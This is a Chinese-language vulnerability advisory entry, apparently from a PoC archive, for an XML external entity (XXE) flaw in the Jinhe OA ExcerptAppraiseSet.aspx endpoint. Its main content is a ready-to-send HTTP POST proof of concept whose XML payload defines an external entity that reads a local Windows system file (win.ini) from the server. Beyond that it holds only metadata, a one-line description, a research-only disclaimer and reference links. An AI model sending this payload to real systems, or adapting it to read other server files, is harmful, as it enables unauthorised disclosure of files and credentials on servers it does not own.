---
title: 金和OA ExcerptAppraiseSet.aspx XXE漏洞
cve: ''
severity: 高危
type: XML 外部实体注入
vendor: 金和
product: 金和OA
published: '2025-10-27'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1982698123486695424
biupoc_url: https://poc.biu.life/ti/XR_XHHMh-DK2JQF0JZ5DOvdiM3AGEFUs4fP5W-fb3s7WO0hhGK8l0d3rUkefqoUMU9SNliWAAmY6FkU0KxRMNl9YFQ
references:
- https://mrxn.net/jswz/jhsoft-ExcerptAppraiseSet-xxe.html
- https://cn-sec.com/archives/4622477.html
- https://cn-sec.com/archives/4654845.html
- https://mrxn.net/tag/web%E5%AE%89%E5%85%A8/page/10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://mrxn.net/tag/XXE
- https://cn-sec.com/archives/4652188.html
---

# 金和OA ExcerptAppraiseSet.aspx XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XR_XHHMh-DK2JQF0JZ5DOvdiM3AGEFUs4fP5W-fb3s7WO0hhGK8l0d3rUkefqoUMU9SNliWAAmY6FkU0KxRMNl9YFQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML 外部实体注入
- **影响产品**：金和OA
- **收录日期**：2025-10-27
- **PoC 状态**：Public

## 描述

金和OA ExcerptAppraiseSet.aspx XXE漏洞

## PoC

```http
POST /c6/Jhsoft.Web.Appraise/ExcerptAppraiseSet.aspx/ HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate, br, zstd
Connection: keep-alive
Content-Length: 127
Content-Type: application/xml
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<root>&xxe;</root>
```

独立文件：[`pocs/2025/2025_金和oa-excerptappraiseset-aspx-xxe漏洞.http`](../../pocs/2025/2025_金和oa-excerptappraiseset-aspx-xxe漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1982698123486695424
- https://mrxn.net/jswz/jhsoft-ExcerptAppraiseSet-xxe.html
- https://cn-sec.com/archives/4622477.html
- https://cn-sec.com/archives/4654845.html
- https://mrxn.net/tag/web%E5%AE%89%E5%85%A8/page/10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://mrxn.net/tag/XXE
- https://cn-sec.com/archives/4652188.html
